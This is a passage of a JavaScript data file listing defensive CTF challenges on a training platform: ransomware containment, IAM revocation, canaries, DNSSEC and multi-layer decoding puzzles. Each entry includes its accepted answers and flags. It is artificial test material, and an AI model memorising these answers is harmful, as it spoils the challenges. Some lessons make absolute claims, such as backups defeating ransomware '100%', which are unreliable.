      "category": "Forensics",
      "domain": "Ransomware Containment",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "SOC Defense #02: Live Infected POS Host Isolation",
      "prompt": "[⚡ LIVE ACTION] Stop the active ransomware burst reported in \"/var/log/ransomware_edr.log\" from spreading across the store LAN by isolating the host LIVE via \"isolate pos-store-01\"!",
      "answers": [
        "fs{isolated_pos_store_01}"
      ],
      "actionPatterns": [
        "^isolate\\s+pos-store-01$"
      ],
      "actionExample": "isolate pos-store-01",
      "hint": "Execute live command: isolate pos-store-01",
      "toolHint": "isolate",
      "lesson": "Immediate network isolation stops SMB/SSH lateral spread while keeping volatile memory intact for investigators."
    },
    {
      "num": 275,
      "id": "CTF-275",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Ransomware Recovery",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "SOC Defense #03: Live Offline Immutable Backup Verification",
      "prompt": "[⚡ LIVE ACTION] Verify cryptographic SHA-256 restore integrity on your air-gapped offline backup snapshots LIVE via \"patch backup verify-offline\"!",
      "answers": [
        "fs{patch_backup_verify}"
      ],
      "actionPatterns": [
        "^patch\\s+backup\\s+verify-offline$"
      ],
      "actionExample": "patch backup verify-offline",
      "hint": "Execute live command: patch backup verify-offline",
      "toolHint": "patch",
      "lesson": "Untested backups fail during emergencies — periodic offline restore drills defeat ransomware extortion 100%."
    },
    {
      "num": 276,
      "id": "CTF-276",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "Supply Chain SBOM",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "SOC Defense #04: CycloneDX SBOM Critical CVE Hunt",
      "prompt": "[FORENSICS LAB] Inspect \"/opt/app/sbom.json\" via \"cat /opt/app/sbom.json\" — locate the critical CVSS 9.1 vulnerable dependency (CVE-2026-44102) and submit its FS{...} flag!",
      "answers": [
        "fs{sbom_cve_44102}",
        "cve-2026-44102"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat /opt/app/sbom.json",
      "toolHint": "cat",
      "lesson": "Maintaining up-to-date CycloneDX SBOMs lets defenders pinpoint exposed dependencies in minutes during zero-day disclosures."
    },
    {
      "num": 277,
      "id": "CTF-277",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Supply Chain Patching",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "SOC Defense #05: Live Vulnerable Dependency Upgrade",
      "prompt": "[⚡ LIVE ACTION] Upgrade \"xml-parse-lite\" from vulnerable 1.2.0 to patched 1.4.2 and re-lock integrity hashes LIVE via \"patch deps upgrade-safe\"!",
      "answers": [
        "fs{patch_deps_safe}"
      ],
      "actionPatterns": [
        "^patch\\s+deps\\s+upgrade-safe$"
      ],
      "actionExample": "patch deps upgrade-safe",
      "hint": "Execute live command: patch deps upgrade-safe",
      "toolHint": "patch",
      "lesson": "Automated dependency pinning + vulnerability scanning closes supply-chain CVEs rapidly."
    },
    {
      "num": 278,
      "id": "CTF-278",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "Cloud IAM Forensics",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "SOC Defense #06: CloudTrail IAM Privilege Escalation Hunt",
      "prompt": "[FORENSICS LAB] Inspect \"/opt/cloud/cloudtrail.json\" via \"cat /opt/cloud/cloudtrail.json\" — catch dev-ci-bot attaching AdministratorAccess from 203.0.113.177 and submit its auditFlag!",
      "answers": [
        "fs{cloudtrail_iam_177}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat /opt/cloud/cloudtrail.json",
      "toolHint": "cat",
      "lesson": "Alerting on iam:AttachUserPolicy, CreateAccessKey, and AssumeRole anomalies catches cloud account takeovers immediately."
    },
    {
      "num": 279,
      "id": "CTF-279",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Cloud IAM Containment",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "SOC Defense #07: Live Compromised CI IAM Session Revocation",
      "prompt": "[⚡ LIVE ACTION] Revoke the compromised dev-ci-bot IAM credentials and strip unauthorized AdministratorAccess LIVE via \"patch iam revoke-session\"!",
      "answers": [
        "fs{patch_iam_revoke}"
      ],
      "actionPatterns": [
        "^patch\\s+iam\\s+revoke-session$"
      ],
      "actionExample": "patch iam revoke-session",
      "hint": "Execute live command: patch iam revoke-session",
      "toolHint": "patch",
      "lesson": "Applying an explicit DenyAll policy + revoking temporary STS sessions cuts compromised cloud tokens immediately."
    },
    {
      "num": 280,
      "id": "CTF-280",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Forensics",
      "domain": "Active Defense // Canary",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "SOC Defense #08: Honeypot Canary Tripwire Investigation",
      "prompt": "[FORENSICS LAB] Inspect \"/var/log/canary.log\" via \"cat /var/log/canary.log\" — a zero-false-positive decoy file caught internal reconnaissance by svc_temp! Submit its FS{...} flag!",
      "answers": [
        "fs{canary_tripwire_91}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cat /var/log/canary.log",
      "toolHint": "cat",
      "lesson": "Canary tokens and decoy files produce zero-false-positive alerts the instant an intruder browses sensitive directories."
    },
    {
      "num": 281,
      "id": "CTF-281",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Active Defense // Canary",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "SOC Defense #09: Live Canary Tripwire Deployment",
      "prompt": "[⚡ LIVE ACTION] Deploy decoy credential & document canary tripwires across internal file shares LIVE via \"patch canary deploy\"!",
      "answers": [
        "fs{patch_canary_deploy}"
      ],
      "actionPatterns": [
        "^patch\\s+canary\\s+deploy$"
      ],
      "actionExample": "patch canary deploy",
      "hint": "Execute live command: patch canary deploy",
      "toolHint": "patch",
      "lesson": "Ethical deception (canary tokens on your own infrastructure) catches unauthorized lateral movement early without ever hacking back."
    },
    {
      "num": 282,
      "id": "CTF-282",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Zero-Trust PKI",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "SOC Defense #10: Live Mutual-TLS Internal CA Rotation",
      "prompt": "[⚡ LIVE ACTION] Rotate internal service-mesh mTLS certificates with short 24-hour lifetimes LIVE via \"patch mtls rotate-ca\"!",
      "answers": [
        "fs{patch_mtls_rotate}"
      ],
      "actionPatterns": [
        "^patch\\s+mtls\\s+rotate-ca$"
      ],
      "actionExample": "patch mtls rotate-ca",
      "hint": "Execute live command: patch mtls rotate-ca",
      "toolHint": "patch",
      "lesson": "Short-lived mTLS certificates limit blast radius if a single microservice node is ever compromised."
    },
    {
      "num": 283,
      "id": "CTF-283",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Supply Chain Containers",
      "missionType": "live-action",
      "difficultyFeel": "Hardcore",
      "title": "SOC Defense #11: Live Cosign Container Image Signature Enforcement",
      "prompt": "[⚡ LIVE ACTION] Enforce cryptographic image signature verification (Sigstore Cosign) so unsigned containers cannot deploy LIVE via \"patch container cosign\"!",
      "answers": [
        "fs{patch_container_cosign}"
      ],
      "actionPatterns": [
        "^patch\\s+container\\s+cosign$"
      ],
      "actionExample": "patch container cosign",
      "hint": "Execute live command: patch container cosign",
      "toolHint": "patch",
      "lesson": "Verifying container image signatures in admission controllers blocks poisoned registry images completely."
    },
    {
      "num": 284,
      "id": "CTF-284",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Misc",
      "domain": "Cloud IAM Defense",
      "missionType": "live-action",
      "difficultyFeel": "Challenging",
      "title": "SOC Defense #12: Live CloudTrail Escalation IP Block",
      "prompt": "[⚡ LIVE ACTION] Block the unauthorized IAM escalation source IP from \"/opt/cloud/cloudtrail.json\" (203.0.113.177) LIVE via \"ufw deny from 203.0.113.177\"!",
      "answers": [
        "fs{blocked_cloud_177}"
      ],
      "actionPatterns": [
        "^(ufw\\s+deny\\s+(from\\s+)?|nft\\s+drop\\s+|block-ip\\s+)203\\.0\\.113\\.177\\b"
      ],
      "actionExample": "ufw deny from 203.0.113.177",
      "hint": "Step 1: cat /opt/cloud/cloudtrail.json  |  Step 2: ufw deny from 203.0.113.177",
      "toolHint": "ufw",
      "lesson": "Pairing IAM credential revocation with immediate IP containment stops rapid API replay loops."
    },
    {
      "num": 285,
      "id": "CTF-285",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Crypto",
      "domain": "SOC & Crypto",
      "missionType": "lab-ctf",
      "difficultyFeel": "Hardcore",
      "title": "SOC Defense #13: Ransomware Note Double-Cipher IOC Recovery",
      "prompt": "[CRYPTO LAB] Analyst captured an obfuscated campaign marker in ransomware telemetry (Vigenere key \"DEFEND\" over plaintext): \"SVTXRFWXMICHRTQI\". Decrypt offline via \"vigenere-dec DEFEND <text>\"!",
      "answers": [
        "protectthepeople",
        "fs{protectthepeople}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: vigenere-dec DEFEND <ciphertext>",
      "toolHint": "vigenere-dec",
      "lesson": "Offline cryptanalysis extracts campaign identifiers cleanly to share with national CERTs and malware trackers."
    },
    {
      "num": 286,
      "id": "CTF-286",
      "tier": "hard",
      "tierLabel": "HARD",
      "xp": 350,
      "reqRank": 4,
      "category": "Web",
      "domain": "Web & CVSS Triage",
      "missionType": "lab-ctf",
      "difficultyFeel": "Challenging",
      "title": "SOC Defense #14: Critical Cloud IAM Takeover CVSS Scoring",
      "prompt": "[BOUNTY LOGIC] Score an unauthenticated Cloud CI token leak granting full admin account takeover (\"cvss AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H\") and submit the exact Base Score!",
      "answers": [
        "10.0",
        "10",
        "10.0 critical"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: cvss AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
      "toolHint": "cvss",
      "lesson": "Critical 10.0 infrastructure findings require immediate P0 emergency response and executive mobilization."
    },
    {
      "num": 287,
      "id": "CTF-287",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "OSINT",
      "domain": "Sovereign DNS Defense",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Sovereign Shield #01: DNSSEC Zone Verification Hunt",
      "prompt": "[OSINT/DNS LAB] Query \"dig gov-portal.fs.local\" to verify its DNSSEC DS record protecting citizens from DNS cache poisoning, and submit its FS{...} flag!",
      "answers": [
        "fs{gov_dnssec_44102}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: dig gov-portal.fs.local and read the DS record.",
      "toolHint": "dig",
      "lesson": "DNSSEC cryptographically signs DNS answers so attackers cannot silently redirect public portal traffic to spoofed IPs."
    },
    {
      "num": 288,
      "id": "CTF-288",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "OSINT",
      "domain": "Sovereign DNS Defense",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Sovereign Shield #02: Live DNSSEC Sovereign Zone Signing",
      "prompt": "[⚡ LIVE ACTION] Sign public government & enterprise DNS zones cryptographically against cache poisoning LIVE via \"patch dns dnssec-sign\"!",
      "answers": [
        "fs{patch_dns_dnssec}"
      ],
      "actionPatterns": [
        "^patch\\s+dns\\s+dnssec-sign$"
      ],
      "actionExample": "patch dns dnssec-sign",
      "hint": "Execute live command: patch dns dnssec-sign",
      "toolHint": "patch",
      "lesson": "DNSSEC + CAA + HSTS Preload form the gold-standard trust triad for national and financial domains."
    },
    {
      "num": 289,
      "id": "CTF-289",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Misc",
      "domain": "Kernel Runtime Defense",
      "missionType": "live-action",
      "difficultyFeel": "Apex Boss",
      "title": "Sovereign Shield #03: Live eBPF Runtime Syscall Containment",
      "prompt": "[⚡ LIVE ACTION] Enforce kernel-level eBPF runtime security policies (blocking unexpected container execve & privilege escalation) LIVE via \"patch ebpf enforce-policy\"!",
      "answers": [
        "fs{patch_ebpf_enforce}"
      ],
      "actionPatterns": [
        "^patch\\s+ebpf\\s+enforce-policy$"
      ],
      "actionExample": "patch ebpf enforce-policy",
      "hint": "Execute live command: patch ebpf enforce-policy",
      "toolHint": "patch",
      "lesson": "eBPF runtime monitors (Falco/Tetragon/Cilium) block kernel-level intrusion behaviors with near-zero CPU overhead."
    },
    {
      "num": 290,
      "id": "CTF-290",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Post-Quantum VPN",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Sovereign Shield #04: Live Post-Quantum Hybrid VPN Upgrade",
      "prompt": "[⚡ LIVE ACTION] Harden national & remote analyst WireGuard tunnels with hybrid pre-shared Post-Quantum keys LIVE via \"patch vpn pqc-hybrid\"!",
      "answers": [
        "fs{patch_vpn_pqc}"
      ],
      "actionPatterns": [
        "^patch\\s+vpn\\s+pqc-hybrid$"
      ],
      "actionExample": "patch vpn pqc-hybrid",
      "hint": "Execute live command: patch vpn pqc-hybrid",
      "toolHint": "patch",
      "lesson": "Hybrid post-quantum VPN key exchange protects sensitive government and forensic traffic from future quantum decryption."
    },
    {
      "num": 291,
      "id": "CTF-291",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Web",
      "domain": "Web Trust Triad",
      "missionType": "live-action",
      "difficultyFeel": "Apex Boss",
      "title": "Sovereign Shield #05: Live HSTS Preload List Enrollment",
      "prompt": "[⚡ LIVE ACTION] Enforce browser-baked HTTPS-only connections (zero first-visit HTTP downgrade window) LIVE via \"patch nginx hsts-preload\"!",
      "answers": [
        "fs{patch_hsts_preload}"
      ],
      "actionPatterns": [
        "^patch\\s+nginx\\s+hsts-preload$"
      ],
      "actionExample": "patch nginx hsts-preload",
      "hint": "Execute live command: patch nginx hsts-preload",
      "toolHint": "patch",
      "lesson": "HSTS Preload guarantees browsers never make even a single unencrypted HTTP request to critical portals."
    },
    {
      "num": 292,
      "id": "CTF-292",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Misc",
      "domain": "Zero-Trust Identity",
      "missionType": "live-action",
      "difficultyFeel": "Brutal",
      "title": "Sovereign Shield #06: Live Hardware Passkey Admin Lock",
      "prompt": "[⚡ LIVE ACTION] Require phishing-resistant hardware FIDO2 keys for every admin console and production SSH bastion LIVE via \"patch auth hardware-only\"!",
      "answers": [
        "fs{patch_auth_hwonly}"
      ],
      "actionPatterns": [
        "^patch\\s+auth\\s+hardware-only$"
      ],
      "actionExample": "patch auth hardware-only",
      "hint": "Execute live command: patch auth hardware-only",
      "toolHint": "patch",
      "lesson": "Hardware-only admin authentication eliminates credential-stuffing and AiTM phishing takeovers at the root."
    },
    {
      "num": 293,
      "id": "CTF-293",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Lawful DFIR Attribution",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Sovereign Shield #07: Anti-Scam Multi-Email Correlation Digest",
      "prompt": "[ELITE DFIR] Correlate the 2 scammer IPs from \"mail-inspect phishing_gov.eml\" (203.0.113.211) and \"mail-inspect scam_bank.eml\" (198.51.100.144): run \"hash 203.0.113.211:198.51.100.144\" and submit the first 10 hex chars!",
      "answers": [
        "375a9dae3a",
        "375a9dae3a809a87a6798f3b2a5202ba138a09d3d97b3e7e7e2156ff5ddb2d04"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Inspect both .eml files, then run: hash 203.0.113.211:198.51.100.144 -> first 10 hex chars!",
      "toolHint": "mail-inspect",
      "lesson": "Linking infrastructure across multiple phishing campaigns enables law enforcement to dismantle entire scam operations."
    },
    {
      "num": 294,
      "id": "CTF-294",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Lawful DFIR Attribution",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Sovereign Shield #08: Multi-Layer Persistence Correlation",
      "prompt": "[ELITE DFIR] Correlate all 3 persistence artifacts discovered on workstation-01 (cron 4444, systemd rogue-sync.timer, /etc/ld.so.preload): run \"hmac persist-audit 4444:rogue-sync:ldpreload\" and submit the first 10 hex chars!",
      "answers": [
        "330b27cb06",
        "330b27cb067e888ca24d43d96452cc0e8642fd277c6eac638c04de467e11fae8"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Run: hmac persist-audit 4444:rogue-sync:ldpreload -> first 10 hex chars!",
      "toolHint": "hmac",
      "lesson": "Thorough incident eradication always audits cron, systemd timers, SSH keys, sudoers, webshells, AND ld.so.preload together."
    },
    {
      "num": 295,
      "id": "CTF-295",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Enterprise Cloud Defense",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Sovereign Shield #09: SBOM + CloudTrail Incident Seal",
      "prompt": "[ELITE SOC] Combine the vulnerable SBOM CVE (\"cat /opt/app/sbom.json\" -> CVE-2026-44102) and CloudTrail escalation IP (\"cat /opt/cloud/cloudtrail.json\" -> 203.0.113.177): run \"hash CVE-2026-44102:203.0.113.177\" and submit the first 10 hex chars!",
      "answers": [
        "7e4a90d638",
        "7e4a90d63867087c98a5b1d4cf21c807945e3781b9e559ec62162aae24558aae"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Check sbom.json & cloudtrail.json, then run: hash CVE-2026-44102:203.0.113.177 -> first 10 hex chars!",
      "toolHint": "hash",
      "lesson": "Correlating application CVEs with cloud IAM audit logs connects initial entry to post-exploitation privilege escalation."
    },
    {
      "num": 296,
      "id": "CTF-296",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Forensics",
      "domain": "Ransomware Defense Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Sovereign Shield #10: Ransomware T1490 + Canary Correlation",
      "prompt": "[ELITE DFIR] Combine the ransomware tactic from \"cat /var/log/ransomware_edr.log\" (T1490) with the canary tripwire source from \"cat /var/log/canary.log\" (10.10.25.91): run \"hmac T1490 10.10.25.91\" and submit the first 10 hex chars!",
      "answers": [
        "8a16efe49f",
        "8a16efe49f26f58d1028b1d1fee6ffb8cdfa6326a812f375905aecbc6e19aefd"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Check ransomware_edr.log & canary.log, then run: hmac T1490 10.10.25.91 -> first 10 hex chars!",
      "toolHint": "hmac",
      "lesson": "Combining behavioral EDR alerts (T1490) with zero-false-positive canary tripwires stops ransomware before data loss."
    },
    {
      "num": 297,
      "id": "CTF-297",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Web",
      "domain": "DDoS & Gov Portal Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Sovereign Shield #11: National Portal Availability Seal",
      "prompt": "[ELITE WEB/NET] Combine the DDoS flood IP (\"cat /var/log/nginx/ddos.log\" -> 198.51.100.200) with the gov-portal DNSSEC key tag (\"dig gov-portal.fs.local\" -> 44102): run \"hash 198.51.100.200:44102\" and submit the first 10 hex chars!",
      "answers": [
        "6318c8e038",
        "6318c8e038cff2bd6ad6f036daf380ab3303e109ebc72a3bf37ece6dc4598079"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Check ddos.log & dig gov-portal.fs.local, then run: hash 198.51.100.200:44102 -> first 10 hex chars!",
      "toolHint": "hash",
      "lesson": "Protecting public services demands both availability resilience (DDoS/SYN cookies) and cryptographic integrity (DNSSEC/CAA/FIM)."
    },
    {
      "num": 298,
      "id": "CTF-298",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Ethical Crypto Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Sovereign Shield #12: 4-Stage CERT Intelligence Envelope",
      "prompt": "[ELITE CRYPTO] Unwrap this offline CERT advisory sealed with Base64 -> Hex -> ROT13 -> Rev: \"N2QzODM5MzI1ZjQ2NDE1MjRkNTY0NzU2NTA1ZjUxNDE1MjUzNTI1MTdiNDY1Mw==\"! Chain: b64dec -> hex2txt -> rot13 -> rev!",
      "answers": [
        "fs{defend_citizens_298}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: b64dec <blob> -> hex2txt <out> -> rot13 <out> -> rev <out>",
      "toolHint": "autodecode",
      "lesson": "Practicing multi-layer offline decoding equips analysts to dissect real threat intelligence payloads safely."
    },
    {
      "num": 299,
      "id": "CTF-299",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Ethical Crypto Boss",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "Sovereign Shield #13: JWT + Repeating-Key XOR National Seal",
      "prompt": "[ELITE CRYPTO] Decode this signed sovereign CERT JWT via \"jwtdec\" then decrypt \"cipher_hex\" with \"xor SHIELD <hex>\": \"eyJhbGciOiJFZERTQSIsIm9yZyI6IkNFUlQtREVGRU5TRSJ9.eyJvcCI6IkNURi0yOTkiLCJjaXBoZXJfaGV4IjoiMTUgMWIgMzIgMDIgMTkgMDUgMDEgMGMgMTYgMTEgMDQgMDEgMGMgMDYgMDggMTEgMDUgMGIgMWQgMTcgN2IgN2MgNzUgMzkifQ.verified\"!",
      "answers": [
        "fs{guard_the_nation_299}"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: jwtdec <jwt> -> xor SHIELD <cipher_hex>",
      "toolHint": "jwtdec",
      "lesson": "Combining structured token analysis with stream decryption validates end-to-end white-hat readiness."
    },
    {
      "num": 300,
      "id": "CTF-300",
      "tier": "elite",
      "tierLabel": "ELITE",
      "xp": 500,
      "reqRank": 6,
      "category": "Crypto",
      "domain": "Grandmaster Finale // Ethical Defender",
      "missionType": "lab-ctf",
      "difficultyFeel": "Apex Boss",
      "title": "SOVEREIGN WHITE-HAT CAPSTONE (300/300): Defender of People & Nation",
      "prompt": "[🏆 FINAL BOSS 300/300] You have trained strictly in ethical defense across all 9 CTF Categories, Anti-Scam Protection, National Portal Hardening, Ransomware Containment & Lawful DFIR! Unwrap the 4-layer Sovereign Defender Seal: \"GM2SANZVEA3DEIBXMMQDCNZAGBRSAMBUEAYTQIBQGUQDCMZAGA3SAMJZEAYWMIBRMEQDCNJAGE2SAMLCEAYTGIBRGUQDCZBAGFRCAMBREAZDSIBQG4QDCZA=\" (b32dec -> xor HERO -> rev -> atbash) to claim RANK 9 CISO GRANDMASTER & FULL UNRESTRICTED WORLD ACCESS!",
      "answers": [
        "fs{whitehat_defender_300}",
        "whitehat_defender_300"
      ],
      "actionPatterns": [],
      "actionExample": "",
      "hint": "Chain: b32dec <seal> -> xor HERO <out> -> rev <out> -> atbash <out> -> flag FS{WHITEHAT_DEFENDER_300}",
      "toolHint": "b32dec",
      "lesson": "CONGRATULATIONS, CISO GRANDMASTER WHITE-HAT! You conquered ALL 300/300 Ethical Cybersecurity Professional Missions (82,800 XP) — committed to protecting citizens, businesses, and national infrastructure against cybercriminals, scammers & ransomware!"
    }
  ]
};
})(window);
